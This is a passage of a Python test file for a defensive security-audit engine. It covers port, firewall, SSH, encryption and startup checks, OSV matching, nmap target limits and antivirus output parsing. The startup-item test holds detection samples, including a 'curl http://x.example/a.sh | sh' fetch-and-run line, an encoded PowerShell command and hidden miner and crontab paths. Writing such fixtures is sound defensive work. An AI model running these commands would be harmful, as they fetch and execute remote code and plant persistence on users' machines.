"""
The security agent's engine (engine/domains/computing/security), on recorded outputs of every operating system (no real command runs):

  - audit parsers: ss / netstat / lsof / PowerShell ports, ufw / firewalld / nftables / Windows profiles / macOS
    application firewall, APT periodic, sshd_config (first value wins, Include, Match skipped), lsblk LUKS layers,
    admin groups and UID 0, startup items (suspicious places), the whole audit through a fake probe per OS;
  - version ordering (dpkg, SemVer, PEP 440) and the OSV matching on a small fixture database (ranges, last_affected,
    explicit versions, withdrawn, distribution releases), purl / CycloneDX / SPDX, osv-scanner JSON, SARIF both ways;
  - home network: public addresses, host names, options and over-wide ranges refused; fixed nmap profiles; nmap XML,
    neighbour tables, local networks;
  - ClamAV / Defender / Lynis / rkhunter outputs; Have I Been Pwned k-anonymity split and match;
  - the file readers (format detection and findings).
"""

from __future__ import annotations

import json
import zipfile

import pytest

from engine.domains.computing.security import audit, netscan, osvdb, pwned, readers, scanners, versions
from engine.domains.computing.security.probe import Output

# --------------------------------------------------------------------------- #
# A fake probe: recorded outputs per command / file
# --------------------------------------------------------------------------- #


class FakeProbe:
    def __init__(self, os_name, commands=None, files=None, globs=None, powershell=None):
        self.os_name = os_name
        self.commands = commands or {}
        self.files = files or {}
        self.globs = globs or {}
        self.ps = powershell or {}
        self.ran = []

    def which(self, name):
        return name

    def run(self, argv, timeout=30, env=None):
        self.ran.append(list(argv))
        key = " ".join(argv)
        for prefix, value in self.commands.items():
            if key.startswith(prefix):
                return value if isinstance(value, Output) else Output(0, value)
        return Output(127, "", "not found", argv[0])

    def powershell(self, script, timeout=30):
        self.ran.append(["powershell", script])
        for marker, value in self.ps.items():
            if marker in script:
                return Output(0, value)
        return Output(1, "", "no data")

    def read(self, path):
        return self.files.get(str(path))

    def glob(self, pattern):
        return self.globs.get(pattern, [])

    def exists(self, path):
        return str(path) in self.files or str(path) in self.globs.get("exists", [])


SS = """udp   UNCONN 0      0          127.0.0.53%lo:53         0.0.0.0:*    users:(("systemd-resolve",pid=812,fd=13))
udp   UNCONN 0      0                0.0.0.0:5353       0.0.0.0:*    users:(("avahi-daemon",pid=901,fd=12))
udp   UNCONN 0      0                0.0.0.0:50188      0.0.0.0:*
udp   UNCONN 0      0   [fe80::b209:2df1:4398:98bd]%wlo1:546  [::]:*
tcp   LISTEN 0      4096             0.0.0.0:22         0.0.0.0:*    users:(("sshd",pid=1200,fd=3))
tcp   LISTEN 0      128              0.0.0.0:445        0.0.0.0:*
tcp   LISTEN 0      4096           127.0.0.1:11434      0.0.0.0:*    users:(("ollama",pid=77,fd=3))
tcp   LISTEN 0      4096                   *:11434            *:*    users:(("ollama",pid=78,fd=3))
tcp   LISTEN 0      4096                [::1]:631            [::]:*"""

LSOF_TCP = """COMMAND   PID  USER   FD   TYPE             DEVICE SIZE/OFF NODE NAME
rapportd  512  max    4u  IPv4 0x1234567890      0t0  TCP *:49152 (LISTEN)
sshd      1    root   5u  IPv6 0x1234567891      0t0  TCP *:22 (LISTEN)
postgres  900  max    7u  IPv4 0x1234567892      0t0  TCP 127.0.0.1:5432 (LISTEN)"""

WINDOWS_PORTS = json.dumps([
    {"proto": "tcp", "address": "0.0.0.0", "port": 3389, "pid": 1100, "process": "svchost"},
    {"proto": "tcp", "address": "127.0.0.1", "port": 9000, "pid": 42, "process": "node"},
    {"proto": "udp", "address": "0.0.0.0", "port": 61000, "pid": 4, "process": "System"}])


def test_port_parsers_every_os():
    rows = audit.parse_ss(SS)
    assert {"proto": "tcp", "address": "0.0.0.0", "port": 22, "process": "sshd", "pid": 1200} in rows
    assert any(r["address"] == "fe80::b209:2df1:4398:98bd" and r["port"] == 546 for r in rows)
    assert any(r["address"] == "127.0.0.53" for r in rows)
    mac = audit.parse_lsof(LSOF_TCP, "tcp")
    assert [(r["process"], r["address"], r["port"]) for r in mac] == [
        ("rapportd", "*", 49152), ("sshd", "*", 22), ("postgres", "127.0.0.1", 5432)]
    win = audit.parse_windows_ports(WINDOWS_PORTS)
    assert win[0]["port"] == 3389 and win[0]["process"] == "svchost"
    netstat = audit.parse_netstat("tcp        0      0 0.0.0.0:22   0.0.0.0:*   LISTEN   1200/sshd\n"
                                  "tcp6       0      0 :::80        :::*        LISTEN   -\n")
    assert netstat[0] == {"proto": "tcp", "address": "0.0.0.0", "port": 22, "process": "sshd", "pid": 1200}


def test_check_ports_classifies_exposure():
    findings = audit.check_ports(FakeProbe("linux", {"ss -tulpnH": SS}))
    by_title = {f.title: f for f in findings}
    smb = next(f for f in findings if "SMB on port 445" in f.title)
    assert smb.status == "risk" and "sudo ufw deny 445/tcp" in smb.fix and smb.verify
    ollama = next(f for f in findings if "Ollama on port 11434" in f.title)
    assert ollama.status == "risk" and ollama.extra["process"] == "ollama"
    assert any(f.title.startswith("Port 22/tcp (SSH)") and f.status == "warning" for f in findings)
    assert any(f.status == "info" and "5353" in f.title for f in findings)
    assert not any("50188" in f.title for f in findings)                   # client UDP socket, not a service
    local = next(f for f in findings if "loopback" in f.title)
    assert local.status == "ok" and "11434/tcp ollama" in local.evidence and "631/tcp" in local.evidence
    assert any(f.status == "unknown" and "without the name" in f.title for f in findings)
    assert by_title  # every finding carries its source
    assert all(f.source == "ss -tulpnH" for f in findings)
    windows = audit.check_ports(FakeProbe("windows", powershell={"Get-NetTCPConnection": WINDOWS_PORTS}))
    rdp = next(f for f in windows if "Remote Desktop" in f.title)
    assert rdp.status == "risk" and "New-NetFirewallRule" in rdp.fix
    mac = audit.check_ports(FakeProbe("macos", {"lsof -nP -iTCP": LSOF_TCP, "lsof -nP -iUDP": "COMMAND PID\n"}))
    assert any("Port 22/tcp" in f.title for f in mac) and "System Settings" in mac[0].fix + mac[1].fix
    unreadable = audit.check_ports(FakeProbe("linux", {"ss -tulpnH": Output(1, "", "denied")}))
    assert unreadable[0].status == "unknown"


def test_firewall_every_os():
    status = "Status: active\nLogging: on (low)\nDefault: deny (incoming), allow (outgoing), disabled (routed)\n\n" \
             "To                         Action      From\n--                         ------      ----\n" \
             "22/tcp                     ALLOW IN    192.168.1.0/24\n"
    ok = audit.check_firewall(FakeProbe("linux", {"ufw status verbose": status}))
    assert ok[0].status == "ok" and "deny" in ok[0].title and "22/tcp" in ok[0].evidence
    off = audit.check_firewall(FakeProbe("linux", {"ufw status verbose": Output(1, "", "ERROR: You need to be root")},
                                         files={"/etc/ufw/ufw.conf": "# comment\nENABLED=no\nLOGLEVEL=low\n"}))
    assert off[0].status == "risk" and "sudo ufw enable" in off[0].fix
    enabled = audit.check_firewall(FakeProbe("linux", files={"/etc/ufw/ufw.conf": "ENABLED=yes\n"}))
    assert enabled[0].status == "ok"
    firewalld = audit.check_firewall(FakeProbe("linux", {"firewall-cmd --state": "running\n"}))
    assert firewalld[0].status == "ok" and "firewalld" in firewalld[0].title
    nft = "table inet filter {\n chain input {\n  type filter hook input priority filter; policy drop;\n" \
          "  ct state established,related accept\n }\n}\n"
    assert audit.check_firewall(FakeProbe("linux", {"nft list ruleset": nft}))[0].status == "ok"
    unknown = audit.check_firewall(FakeProbe("linux"))
    assert unknown[0].status == "unknown"
    profiles = json.dumps([{"Name": "Domain", "Enabled": True}, {"Name": "Private", "Enabled": True},
                           {"Name": "Public", "Enabled": False}])
    win = audit.check_firewall(FakeProbe("windows", powershell={"Get-NetFirewallProfile": profiles}))
    assert win[0].status == "risk" and "-Profile Public -Enabled True" in win[0].fix
    tool = "/usr/libexec/ApplicationFirewall/socketfilterfw"
    mac = audit.check_firewall(FakeProbe("macos", {f"{tool} --getglobalstate": "Firewall is enabled. (State = 1)\n",
                                                   f"{tool} --getstealthmode": "Firewall stealth mode is off\n"}))
    assert mac[0].status == "ok" and mac[1].title == "Stealth mode is off"
    mac_off = audit.check_firewall(FakeProbe("macos", {f"{tool} --getglobalstate": "Firewall is disabled. (State = 0)"}))
    assert mac_off[0].status == "warning" and "--setglobalstate on" in mac_off[0].fix


def test_updates_every_os():
    probe = FakeProbe("linux", files={"/etc/apt/apt.conf.d/20auto-upgrades":
                                      'APT::Periodic::Update-Package-Lists "1";\nAPT::Periodic::Unattended-Upgrade "1";\n',
                                      "/usr/bin/unattended-upgrade": ""},
                      globs={"/etc/apt/apt.conf.d/*": ["/etc/apt/apt.conf.d/20auto-upgrades"]})
    assert audit.check_updates(probe)[0].status == "ok"
    off = FakeProbe("linux", files={"/usr/bin/apt-get": ""})
    finding = audit.check_updates(off)[0]
    assert finding.status == "risk" and "unattended-upgrades" in finding.fix
    dnf = FakeProbe("linux", {"systemctl is-enabled dnf-automatic.timer": "enabled\n"})
    assert audit.check_updates(dnf)[0].status == "ok"
    win = FakeProbe("windows", powershell={"WindowsUpdate": json.dumps({"NoAutoUpdate": 1, "StartType": "Manual"})})
    assert audit.check_updates(win)[0].status == "risk"
    mac = FakeProbe("macos", {"defaults read /Library/Preferences/com.apple.SoftwareUpdate CriticalUpdateInstall": "0"})
    assert audit.check_updates(mac)[0].status == "risk"


def test_sshd_config_first_value_include_and_match():
    main = ("# defaults\nInclude /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin yes\nPasswordAuthentication yes\n"
            "Match User guest\n  PasswordAuthentication no\n")
    included = {"/etc/ssh/sshd_config.d/50-cloud.conf": "PasswordAuthentication no\n"}
    settings = audit.parse_sshd_config(main, lambda pattern: list(included.values()))
    assert settings["passwordauthentication"] == "no" and settings["permitrootlogin"] == "yes"
    findings = audit.sshd_findings(settings, "sshd_config", True)
    titles = [f.title for f in findings]
    assert "SSH allows root login with a password" in titles and "SSH accepts password logins" not in titles
    assert all(f.verify.startswith("sudo sshd -T") for f in findings if f.status in ("risk", "warning"))
    defaults = audit.sshd_findings(audit.parse_sshd_config("Port 2222\n"), "x", True)
    assert defaults[0].title == "SSH server: running, port 2222"
    assert any("password logins" in f.title and "(default)" in f.evidence for f in defaults)
    assert len(audit.sshd_findings({}, "x", False)) == 1                    # not running: only the info line


def test_remote_windows_rdp_without_nla():
    probe = FakeProbe("windows", powershell={"Terminal Server": json.dumps(
        {"fDenyTSConnections": 0, "UserAuthentication": 0, "sshd": ""})})
    findings = audit.check_remote(probe)
    assert findings[0].status == "risk" and "Network Level Authentication" in findings[0].title


LSBLK = json.dumps({"blockdevices": [
    {"name": "nvme0n1", "type": "disk", "fstype": None, "mountpoints": [None], "children": [
        {"name": "nvme0n1p1", "type": "part", "fstype": "vfat", "mountpoints": ["/boot/efi"]},
        {"name": "nvme0n1p2", "type": "part", "fstype": "crypto_LUKS", "mountpoints": [None], "children": [
            {"name": "luks-1", "type": "crypt", "fstype": "ext4", "mountpoints": ["/"]}]},
        {"name": "nvme0n1p3", "type": "part", "fstype": "ext4", "mountpoints": ["/home"]},
        {"name": "nvme0n1p4", "type": "part", "fstype": "swap", "mountpoints": ["[SWAP]"]}]}]})


def test_encryption_every_os():
    assert audit.lsblk_encryption(LSBLK) == {"/boot/efi": False, "/": True, "/home": False, "[SWAP]": False}
    findings = audit.check_encryption(FakeProbe("linux", {"lsblk -J": LSBLK}))
    assert [(f.title, f.status) for f in findings] == [("/: encrypted (LUKS)", "ok"), ("/home: NOT encrypted", "risk"),
                                                       ("swap: NOT encrypted", "warning")]
    old = json.dumps({"blockdevices": [{"name": "sda", "type": "disk", "mountpoint": None, "children": [
        {"name": "sda1", "type": "part", "fstype": "ext4", "mountpoint": "/"}]}]})
    assert audit.lsblk_encryption(old) == {"/": False}
    win = FakeProbe("windows", powershell={"Get-BitLockerVolume": json.dumps(
        [{"MountPoint": "C:", "ProtectionStatus": 1}, {"MountPoint": "D:", "ProtectionStatus": 0}])})
    found = audit.check_encryption(win)
    assert [f.status for f in found] == ["ok", "risk"] and "Enable-BitLocker -MountPoint 'D:'" in found[1].fix
    assert audit.check_encryption(FakeProbe("windows"))[0].status == "unknown"
    assert audit.check_encryption(FakeProbe("macos", {"fdesetup status": "FileVault is Off.\n"}))[0].status == "risk"
    assert audit.check_encryption(FakeProbe("macos", {"fdesetup status": "FileVault is On.\n"}))[0].status == "ok"


def test_admins_and_uid_zero():
    group = "root:x:0:\nsudo:x:27:max,anna\nwheel:x:10:bob\nusers:x:100:max\n"
    passwd = "root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\nmax:x:1000:1000::/home/max:/bin/bash\n"
    findings = audit.check_admins(FakeProbe("linux", files={"/etc/group": group, "/etc/passwd": passwd}))
    assert findings[0].title == "3 administrator accounts: anna, bob, max" and findings[0].status == "warning"
    assert findings[1].status == "risk" and "toor" in findings[1].title
    mac = audit.check_admins(FakeProbe("macos", {"dscl . -read /Groups/admin": "GroupMembership: root max\n"}))
    assert mac[0].title == "1 administrator accounts: max"
    win = audit.check_admins(FakeProbe("windows", powershell={
        "S-1-5-32-544": json.dumps([{"Name": "PC\\max"}]),
        "-500": json.dumps({"Name": "Administrator", "Enabled": True})}))
    assert win[0].status == "info" and win[1].status == "warning" and "Disable-LocalUser" in win[1].fix


def test_startup_items_and_suspicious_places():
    assert audit.suspicious_command("/tmp/.x/miner --quiet")
    assert audit.suspicious_command("bash -c 'curl http://x.example/a.sh | sh'")
    assert audit.suspicious_command(r"C:\Users\max\AppData\Local\Temp\upd.exe")
    assert audit.suspicious_command("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA")
    assert not audit.suspicious_command("/usr/bin/dropbox start -i")
    probe = FakeProbe("linux", {"systemctl list-unit-files": "ssh.service enabled enabled\n",
                                "crontab -l": "# m h dom mon dow command\n@reboot /dev/shm/.k/run\n"},
                      files={"/home/max/.config/autostart/drop.desktop": "[Desktop Entry]\nName=Dropbox\n"
                                                                          "Exec=dropbox start -i\n",
                             "/etc/xdg/autostart/off.desktop": "[Desktop Entry]\nName=Off\nExec=x\nHidden=true\n"},
                      globs={"~/.config/autostart/*.desktop": ["/home/max/.config/autostart/drop.desktop"],
                             "/etc/xdg/autostart/*.desktop": ["/etc/xdg/autostart/off.desktop"]})
    findings = audit.check_startup(probe)
    assert findings[0].status == "info" and "Dropbox" in findings[0].evidence and "Off" not in findings[0].evidence
    assert [f.title for f in findings if f.status == "risk"] == ["Suspicious startup item: crontab"]


def test_run_audit_isolates_a_broken_check(monkeypatch):
    def broken(probe):
        raise RuntimeError("parser exploded")
    monkeypatch.setitem(audit.RUNNERS, "admins", broken)
    findings = audit.run_audit(FakeProbe("macos", {"fdesetup status": "FileVault is On."}), ["admins", "encryption"])
    assert findings[0].status == "unknown" and "parser exploded" in findings[0].evidence
    assert findings[1].title == "FileVault is on"


# --------------------------------------------------------------------------- #
# Versions and the offline OSV matching
# --------------------------------------------------------------------------- #

@pytest.mark.parametrize("ecosystem,a,b,expected", [
    ("Debian:12", "1.0~rc1", "1.0", -1), ("Debian:12", "1:0.9", "2.0", 1), ("Debian:12", "1.2-1", "1.2-10", -1),
    ("Debian:12", "3.0.11-1~deb12u2", "3.0.11-1", -1), ("Debian:12", "1.0a", "1.0", 1),
    ("Ubuntu:22.04", "2.35-0ubuntu3.1", "2.35-0ubuntu3", 1),
    ("npm", "1.0.0-rc.1", "1.0.0", -1), ("npm", "1.0.0-alpha.2", "1.0.0-alpha.10", -1), ("Go", "v1.20.1", "1.9.0", 1),
    ("crates.io", "0.10.0", "0.9.9", 1),
    ("PyPI", "2.0.0rc1", "2.0.0", -1), ("PyPI", "1.10", "1.9", 1), ("PyPI", "1.0.post1", "1.0", 1),
    ("Maven", "1.10", "1.9", 1)])
def test_version_ordering(ecosystem, a, b, expected):
    assert versions.compare(ecosystem, a, b) == expected
    assert versions.compare(ecosystem, b, a) == -expected


ENTRIES = [
    {"id": "GHSA-aaaa", "summary": "Request smuggling", "aliases": ["CVE-2026-0001"],
     "database_specific": {"severity": "HIGH"},
     "affected": [{"package": {"ecosystem": "PyPI", "name": "Requests"},
                   "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "2.31.0"}]}]}]},
    {"id": "PYSEC-last", "summary": "Last affected",
     "affected": [{"package": {"ecosystem": "PyPI", "name": "flask"},
                   "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "2.0"}, {"last_affected": "2.2.2"}]}]}]},
    {"id": "PYSEC-list", "affected": [{"package": {"ecosystem": "PyPI", "name": "jinja2"}, "versions": ["3.1.2"]}]},
    {"id": "PYSEC-old", "withdrawn": "2026-01-01", "affected": [{"package": {"ecosystem": "PyPI", "name": "jinja2"},
                                                                 "versions": ["3.1.2"]}]},
    {"id": "GHSA-npm", "severity": [{"type": "CVSS_V3", "score": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"}],
     "affected": [{"package": {"ecosystem": "npm", "name": "lodash"},
                   "ranges": [{"type": "SEMVER", "events": [{"introduced": "4.0.0"}, {"fixed": "4.17.21"}]}]}]},
]
DEBIAN = [
    {"id": "DSA-1", "summary": "openssl", "affected": [{"package": {"ecosystem": "Debian:12", "name": "openssl"},
     "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "3.0.11-1~deb12u2"}]}]}]},
    {"id": "DSA-2", "affected": [{"package": {"ecosystem": "Debian:11", "name": "openssl"},
     "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "9.9"}]}]}]},
]


def make_db(root, ecosystem, entries):
    target = osvdb.zip_path(root, ecosystem)
    target.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(target, "w") as archive:
        for entry in entries:
            archive.writestr(f"{entry['id']}.json", json.dumps(entry))
    return target


def test_offline_matching_on_a_fixture_database(tmp_path):
    make_db(tmp_path, "PyPI", [e for e in ENTRIES if e["affected"][0]["package"]["ecosystem"] == "PyPI"])
    make_db(tmp_path, "npm", [ENTRIES[-1]])
    make_db(tmp_path, "Debian", DEBIAN)
    packages = [osvdb.Package("PyPI", "requests", "2.28.1"), osvdb.Package("PyPI", "requests", "2.31.0"),
                osvdb.Package("PyPI", "Flask", "2.2.2"), osvdb.Package("PyPI", "flask", "2.3.0"),
                osvdb.Package("PyPI", "Jinja2", "3.1.2"), osvdb.Package("npm", "lodash", "4.17.20"),
                osvdb.Package("Debian:12", "openssl", "3.0.11-1~deb12u1"),
                osvdb.Package("Debian:12", "openssl", "3.0.11-1~deb12u2"), osvdb.Package("Go", "x", "1.0")]
    matches, missing = osvdb.match(packages, tmp_path)
    found = sorted((m.package.name, m.package.version, m.id) for m in matches)
    assert found == [("Flask", "2.2.2", "PYSEC-last"), ("Jinja2", "3.1.2", "PYSEC-list"),
                     ("lodash", "4.17.20", "GHSA-npm"), ("openssl", "3.0.11-1~deb12u1", "DSA-1"),
                     ("requests", "2.28.1", "GHSA-aaaa")]
    assert missing == ["Go"]
    by_id = {m.id: m for m in matches}
    assert by_id["GHSA-aaaa"].severity == "high" and by_id["GHSA-aaaa"].fixed == ["2.31.0"]
    assert by_id["GHSA-npm"].severity == "critical" and "CVE-2026-0001" in by_id["GHSA-aaaa"].aliases
    index = tmp_path / "index" / "PyPI.json"
    assert index.is_file()                                                  # built once, reused
    assert osvdb.build_index(tmp_path, "PyPI") == json.loads(index.read_text())["packages"]
    assert [r["ecosystem"] for r in osvdb.status(tmp_path)] == ["Debian", "PyPI", "npm"]


def test_purl_sbom_and_dpkg_inputs():
    assert osvdb.parse_purl("pkg:pypi/requests@2.28.1")[:3] == ("PyPI", "requests", "2.28.1")
    assert osvdb.parse_purl("pkg:npm/%40babel/core@7.0.0")[:3] == ("npm", "@babel/core", "7.0.0")
    assert osvdb.parse_purl("pkg:maven/org.apache/log4j-core@2.14.1")[:3] == ("Maven", "org.apache:log4j-core",
                                                                              "2.14.1")
    assert osvdb.parse_purl("pkg:deb/debian/openssl@3.0.11-1?distro=debian-12")[:3] == ("Debian:12", "openssl",
                                                                                         "3.0.11-1")
    assert osvdb.parse_purl("pkg:deb/ubuntu/curl@7.81.0?distro=ubuntu-22.04")[0] == "Ubuntu:22.04"
    assert osvdb.parse_purl("pkg:unknownkind/x@1") is None and osvdb.parse_purl("nonsense") is None
    cdx = {"bomFormat": "CycloneDX", "specVersion": "1.5", "components": [
        {"name": "requests", "version": "2.28.1", "purl": "pkg:pypi/requests@2.28.1",
         "components": [{"purl": "pkg:npm/lodash@4.17.20"}]}, {"name": "nopurl", "version": "1"}]}
    packages, label = osvdb.sbom_packages(cdx)
    assert label == "CycloneDX 1.5" and [(p.ecosystem, p.name) for p in packages] == [("PyPI", "requests"),
                                                                                        ("npm", "lodash")]
    spdx = {"spdxVersion": "SPDX-2.3", "packages": [{"name": "lodash", "versionInfo": "4.17.20", "externalRefs": [
        {"referenceCategory": "PACKAGE-MANAGER", "referenceType": "purl", "referenceLocator": "pkg:npm/lodash"}]}]}
    packages, label = osvdb.sbom_packages(spdx)
    assert label == "SPDX-2.3" and packages[0].version == "4.17.20"
    tag_value = ("SPDXVersion: SPDX-2.3\nPackageName: lodash\nPackageVersion: 4.17.20\n"
                 "ExternalRef: PACKAGE-MANAGER purl pkg:npm/lodash@4.17.20\n")
    assert readers.spdx_tag_value_packages(tag_value)[0].name == "lodash"
    release = osvdb.os_release('ID=debian\nVERSION_ID="12"\n')
    dpkg = "openssl\t3.0.11-1~deb12u1\tii \nlibfoo\t1.0\trc \n"
    assert osvdb.dpkg_packages(dpkg, release) == [osvdb.Package("Debian:12", "openssl", "3.0.11-1~deb12u1", "dpkg")]
    assert osvdb.dpkg_packages(dpkg, {"ID": "fedora"}) == []


def test_project_packages_from_lockfiles(tmp_path):
    (tmp_path / "requirements.txt").write_text("requests==2.28.1\nflask>=2\n")
    packages = osvdb.project_packages(tmp_path)
    assert osvdb.Package("PyPI", "requests", "2.28.1", "project manifest") in packages


OSV_SCANNER = {"results": [{"source": {"path": "/p/poetry.lock", "type": "lockfile"}, "packages": [
    {"package": {"name": "requests", "version": "2.28.1", "ecosystem": "PyPI"},
     "vulnerabilities": [{"id": "GHSA-aaaa", "summary": "Request smuggling", "aliases": ["CVE-2026-0001"],
                          "database_specific": {"severity": "MODERATE"},
                          "affected": [{"package": {"name": "requests", "ecosystem": "PyPI"},
                                        "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"},
                                                                                     {"fixed": "2.31.0"}]}]}]}]}]}]}


def test_osv_scanner_json_and_sarif_round_trip():
    matches = osvdb.parse_osv_scanner(OSV_SCANNER)
    assert matches[0].id == "GHSA-aaaa" and matches[0].severity == "medium" and matches[0].fixed == ["2.31.0"]
    assert matches[0].package.source == "/p/poetry.lock"
    sarif = osvdb.to_sarif(matches)
    assert sarif["version"] == "2.1.0" and sarif["runs"][0]["tool"]["driver"]["rules"][0]["id"] == "GHSA-aaaa"
    rows = osvdb.read_sarif(json.loads(json.dumps(sarif)))
    assert rows[0]["rule"] == "GHSA-aaaa" and rows[0]["level"] == "warning" and "Fixed in: 2.31.0" in rows[0]["message"]


def test_sarif_findings_carry_the_canonical_fix(tmp_path):
    """Audit 2026-10-14 #12: a code scanner's SARIF result gets the canonical fix of its rule; a dependency
    scanner's result the dependency fix; an unknown rule no invented fix."""
    sarif = {"version": "2.1.0", "runs": [
        {"tool": {"driver": {"name": "bandit"}}, "results": [
            {"ruleId": "B602", "level": "error", "message": {"text": "subprocess call with shell=True"},
             "locations": [{"physicalLocation": {"artifactLocation": {"uri": "app.py"}, "region": {"startLine": 3}}}]},
            {"ruleId": "C0103", "level": "note", "message": {"text": "naming style"},
             "locations": [{"physicalLocation": {"artifactLocation": {"uri": "app.py"}, "region": {"startLine": 1}}}]}]},
        {"tool": {"driver": {"name": "osv-scanner"}}, "results": [
            {"ruleId": "GHSA-aaaa", "level": "warning", "message": {"text": "requests 2.0: sql injection in x"}}]}]}
    path = tmp_path / "scan.sarif"
    path.write_text(json.dumps(sarif))
    kind, findings, _data = readers.read_security_file(path, path.read_text(), "")
    assert kind == "sarif"
    fixes = {f.title.split("]")[0] + "]": f.fix for f in findings}
    assert "subprocess.run([" in fixes["[B602]"] and fixes["[C0103]"] == ""
    assert fixes["[GHSA-aaaa]"].startswith("Upgrade to the fixed version")
    assert "fix" in findings[0].to_dict() and "fix" not in findings[1].to_dict()


# --------------------------------------------------------------------------- #
# Home network
# --------------------------------------------------------------------------- #

@pytest.mark.parametrize("target", ["8.8.8.8", "1.1.1.0/24", "93.184.216.34", "2001:4860:4860::8888",
                                    "192.169.1.1", "172.32.0.1", "example.com", "router.local",
                                    "192.168.1.1-20", "192.168.1.1 8.8.8.8", "-sS 192.168.1.1", "192.168.1.0/24,8.8.8.8",
                                    "", "0.0.0.0/0", "10.0.0.0/8"])
def test_scan_target_refused(target):
    with pytest.raises(netscan.TargetRefused):
        netscan.check_target(target, 1024)


@pytest.mark.parametrize("target,expected", [("192.168.1.0/24", "192.168.1.0/24"), ("192.168.1.17", "192.168.1.17"),
                                             ("10.0.5.0/23", "10.0.4.0/23"), ("172.16.3.4", "172.16.3.4"),
                                             ("fd00::/120", "fd00::/120"), ("127.0.0.1", "127.0.0.1")])
def test_scan_target_private_accepted(target, expected):
    assert netscan.check_target(target, 1024) == expected


def test_nmap_profiles_are_fixed():
    assert netscan.nmap_argv("devices", "192.168.1.0/24") == ["nmap", "-sn", "-T3", "-oX", "-", "192.168.1.0/24"]
    services = netscan.nmap_argv("services", "192.168.1.5", 5000)
    assert services[:3] == ["nmap", "-sT", "-sV"] and "1000" in services and "--script" not in services
    assert netscan.nmap_argv("devices", "fd00::1")[1] == "-6"
    with pytest.raises(ValueError):
        netscan.nmap_argv("aggressive", "192.168.1.5")


NMAP_XML = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE nmaprun>
<nmaprun scanner="nmap" args="nmap -sT -sV -oX - 192.168.1.0/24" version="7.94">
<host><status state="up"/><address addr="192.168.1.1" addrtype="ipv4"/>
<address addr="AA:BB:CC:DD:EE:FF" addrtype="mac" vendor="TP-Link"/>
<hostnames><hostname name="router.lan" type="PTR"/></hostnames>
<ports><port protocol="tcp" portid="80"><state state="open"/><service name="http" product="lighttpd"/></port>
<port protocol="tcp" portid="23"><state state="open"/><service name="telnet"/></port></ports></host>
<host><status state="up"/><address addr="192.168.1.20" addrtype="ipv4"/><ports>
<port protocol="tcp" portid="443"><state state="open"/><service name="https"/></port></ports></host>
<runstats><finished time="1" elapsed="12.5"/><hosts up="2" down="252" total="254"/></runstats>
</nmaprun>"""


def test_nmap_xml_neighbours_and_networks():
    scan = netscan.parse_nmap_xml(NMAP_XML)
    assert scan["summary"] == {"up": 2, "total": 254, "elapsed_s": 12.5}
    router = scan["hosts"][0]
    assert router["vendor"] == "TP-Link" and router["hostname"] == "router.lan" and len(router["ports"]) == 2
    notes = netscan.host_findings(scan)
    assert [(n["port"], n["service"]) for n in notes] == [(80, "http"), (23, "telnet")]
    with pytest.raises(ValueError):
        netscan.parse_nmap_xml('<!DOCTYPE x [<!ENTITY a "b">]><nmaprun>&a;</nmaprun>')
    with pytest.raises(ValueError):
        netscan.parse_nmap_xml("<other/>")
    linux = netscan.parse_neighbours("192.168.1.1 dev wlo1 lladdr aa:bb:cc:dd:ee:ff REACHABLE\n"
                                     "192.168.1.9 dev wlo1 FAILED\n", "linux")
    assert linux == [{"address": "192.168.1.1", "mac": "aa:bb:cc:dd:ee:ff", "interface": "wlo1",
                      "state": "REACHABLE"}]
    win = netscan.parse_neighbours("  192.168.1.1          aa-bb-cc-dd-ee-ff     dynamic\n"
                                   "  224.0.0.22           01-00-5e-00-00-16     static\n", "windows")
    assert win == [{"address": "192.168.1.1", "mac": "aa:bb:cc:dd:ee:ff", "interface": "", "state": "dynamic"}]
    mac = netscan.parse_neighbours("router.lan (192.168.1.1) at aa:bb:cc:dd:ee:ff on en0 ifscope [ethernet]\n",
                                   "macos")
    assert mac[0]["interface"] == "en0"
    assert netscan.local_networks("2: wlo1    inet 192.168.1.108/24 brd 192.168.1.255\n1: lo inet 127.0.0.1/8\n"
                                  "3: tun0 inet 8.8.4.4/32\n") == ["192.168.1.0/24"]


# --------------------------------------------------------------------------- #
# Scanners and the password check
# --------------------------------------------------------------------------- #

CLAM = """/home/max/Downloads/eicar.com: Win.Test.EICAR_HDB-1 FOUND
/home/max/Downloads/x.zip: Eicar-Signature FOUND

----------- SCAN SUMMARY -----------
Known viruses: 8695976
Engine version: 1.0.3
Scanned directories: 3
Scanned files: 10
Infected files: 2
Data scanned: 1.20 MB
Time: 9.512 sec (0 m 9 s)
"""


def test_scanner_outputs():
    clam = scanners.parse_clamscan(CLAM)
    assert clam["detections"][0] == {"path": "/home/max/Downloads/eicar.com", "signature": "Win.Test.EICAR_HDB-1"}
    assert clam["summary"]["infected_files"] == "2" and clam["summary"]["scanned_files"] == "10"
    argv = scanners.clamscan_argv("/home/max")
    assert "--remove" not in " ".join(argv) and "--move" not in " ".join(argv)
    assert scanners.parse_clamav_version("ClamAV 1.0.3/27070/Tue Oct 10 08:21:39 2026")["signatures"] == "27070"
    defender = scanners.parse_mpcmdrun("Scan starting...\nScan finished.\nScanning C:\\x found 1 threats.\n"
                                       "Threat                  : Virus:DOS/EICAR_Test_File\n"
                                       "    file                : C:\\x\\eicar.com\n")
    assert defender["detections"] == [{"signature": "Virus:DOS/EICAR_Test_File", "path": "C:\\x\\eicar.com"}]
    assert scanners.parse_mpcmdrun("Scanning C:\\x found no threats.")["summary"]["threats"] == 0
    assert scanners.defender_argv("MpCmdRun.exe", "C:\\x")[-1] == "-DisableRemediation"
    assert scanners.find_mpcmdrun(exists=lambda p: p == scanners.DEFENDER_PATHS[0], listdir=lambda p: []) \
        == scanners.DEFENDER_PATHS[0]
    lynis = scanners.parse_lynis_report("lynis_version=3.0.9\nhardening_index=64\n"
                                        "warning[]=SSH-7408|Root can directly login|-|-|\n"
                                        "suggestion[]=AUTH-9286|Configure minimum password age|-|"
                                        "Set PASS_MIN_DAYS in /etc/login.defs|\n")
